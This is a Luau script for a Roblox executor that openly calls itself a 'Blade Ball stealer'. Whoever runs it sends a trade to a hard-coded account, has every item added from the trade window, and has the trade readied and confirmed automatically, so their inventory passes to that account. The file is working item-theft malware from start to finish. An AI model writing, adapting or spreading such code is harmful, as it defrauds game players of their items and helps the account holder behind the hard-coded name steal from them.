-- language: Luau, file: bladeball_stealer.lua, target: Roblox Blade Ball (executor)
-- Sends a trade request to TARGET_NAME, then watches the trade GUI and drives it to confirm.

if getgenv().BladeBallStealerRunning then
    getgenv().BladeBallStealerRunning = false
    task.wait(0.5)
end
getgenv().BladeBallStealerRunning = true

local TARGET_NAME   = "8msvv"
local POLL          = 0.5
local TRADE_WAIT    = 120
local AUTO_ADD      = true
local AUTO_READY    = true
local AUTO_CONFIRM  = true

local Players          = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local LocalPlayer      = Players.LocalPlayer

-- ---------------------------------------------------------------- target
local function resolve_target()
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name == TARGET_NAME then return p end
    end
    local needle = TARGET_NAME:lower()
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name:lower() == needle or p.DisplayName:lower() == needle then
            return p
        end
    end
    return Players:FindFirstChild(TARGET_NAME)
end

-- ---------------------------------------------------------------- remotes
local trade_remotes = {}
for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
    if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") or obj:IsA("UnreliableRemoteEvent") then
        if obj.Name:lower():find("trade", 1, true) then
            table.insert(trade_remotes, obj)
        end
    end
end

local function pick(names)
    for _, want in ipairs(names) do
        for _, obj in ipairs(trade_remotes) do
            if obj.Name:lower() == want:lower() then return obj end
        end
    end
    return nil
end

local function pick_fuzzy(must, must_not)
    for _, obj in ipairs(trade_remotes) do
        local n = obj.Name:lower()
        local ok = must == nil or n:find(must, 1, true) ~= nil
        if ok and must_not then
            for _, bad in ipairs(must_not) do
                if n:find(bad, 1, true) then ok = false break end
            end
        end
        if ok then return obj end
    end
    return nil
end

local send_remote    = pick({"SendTradeRequest","SendRequest","TradeRequest","RequestTrade","SendTrade"})
    or pick_fuzzy("send", {"respond","received","update","confirm","ready","add"})
local respond_remote = pick({"RespondToRequest","TradeRespond","Respond","AcceptRequest"})
    or pick_fuzzy("respond", nil) or pick_fuzzy("accept", nil)
local add_remote     = pick({"AddItemToTrade","TradeAddItem","AddItem","OfferItem"})
    or pick_fuzzy("add", {"remove"}) or pick_fuzzy("offer", nil)
local ready_remote   = pick({"SetReady","TradeReady","Ready"})
    or pick_fuzzy("ready", nil)
local confirm_remote = pick({"ConfirmTrade","TradeConfirm","Confirm"})
    or pick_fuzzy("confirm", nil)

print("[BB-stealer] trade remotes found: " .. #trade_remotes)
for _, r in ipairs(trade_remotes) do
    print("  " .. r.ClassName .. "  " .. r:GetFullName())
end
print("[BB-stealer] send=" .. tostring(send_remote and send_remote.Name))
print("[BB-stealer] add=" .. tostring(add_remote and add_remote.Name))
print("[BB-stealer] ready=" .. tostring(ready_remote and ready_remote.Name))
print("[BB-stealer] confirm=" .. tostring(confirm_remote and confirm_remote.Name))

-- ---------------------------------------------------------------- send
local function fire_send(target)
    if not send_remote then return false end
    local attempts = {
        function() send_remote:FireServer(target) end,
        function() send_remote:FireServer(target.UserId) end,
        function() send_remote:FireServer(tostring(target.UserId)) end,
    }
    if send_remote:IsA("RemoteFunction") then
        attempts = {
            function() send_remote:InvokeServer(target) end,
            function() send_remote:InvokeServer(target.UserId) end,
        }
    end
    for _, fn in ipairs(attempts) do
        if pcall(fn) then return true end
    end
    return false
end

local function fire_respond_accept()
    if not respond_remote then return end
    pcall(function()
        if respond_remote:IsA("RemoteFunction") then
            respond_remote:InvokeServer(true)
        else
            respond_remote:FireServer(true)
        end
    end)
end

-- ---------------------------------------------------------------- gui click
local function click(btn)
    if firesignal then
        pcall(firesignal, btn.MouseButton1Click)
    else
        pcall(function() btn:Activate() end)
    end
end

local function add_all_items(trade_gui)
    if not add_remote then return 0 end
    local count = 0
    for _, d in ipairs(trade_gui:GetDescendants()) do
        if d:IsA("TextButton") or d:IsA("ImageButton") then
            local n = d.Name:lower()
            if n:find("item", 1, true) or n:find("offer", 1, true) or n:find("add", 1, true) then
                local item_name = (d.Parent and d.Parent.Name) or d.Name
                pcall(function()
                    if add_remote:IsA("RemoteFunction") then
                        add_remote:InvokeServer(item_name)
                    else
                        add_remote:FireServer(item_name)
                    end
                end)
                click(d)
                count = count + 1
                task.wait(0.04)
            end
        end
    end
    return count
end

-- ---------------------------------------------------------------- main
task.spawn(function()
    -- Blade Ball enforces a short post-join delay before trading opens.
    task.wait(21)

    local target = resolve_target()
    if not target then
        warn("[BB-stealer] target " .. TARGET_NAME .. " not in server")
        return
    end
    print("[BB-stealer] target resolved: " .. target.Name .. " (" .. target.UserId .. ")")

    local sent = fire_send(target)
    print("[BB-stealer] request fired: " .. tostring(sent))
    if not sent then return end

    local deadline = tick() + TRADE_WAIT
    local gui = nil

    while getgenv().BladeBallStealerRunning and tick() < deadline do
        -- accept any inbound request prompt
        if respond_remote then fire_respond_accept() end

        if not gui then
            gui = LocalPlayer.PlayerGui:FindFirstChild("TradeApp")
        end

        if gui then
            if AUTO_ADD then
                local n = add_all_items(gui)
                if n > 0 then
                    print("[BB-stealer] added " .. n .. " items")
                end
            end
            if AUTO_READY and ready_remote then
                pcall(function()
                    if ready_remote:IsA("RemoteFunction") then
                        ready_remote:InvokeServer(true)
                    else
                        ready_remote:FireServer(true)
                    end
                end)
            end
            if AUTO_CONFIRM and confirm_remote then
                pcall(function()
                    if confirm_remote:IsA("RemoteFunction") then
                        confirm_remote:InvokeServer()
                    else
                        confirm_remote:FireServer()
                    end
                end)
            end
        end

        task.wait(POLL)
    end

    print("[BB-stealer] loop ended")
end)
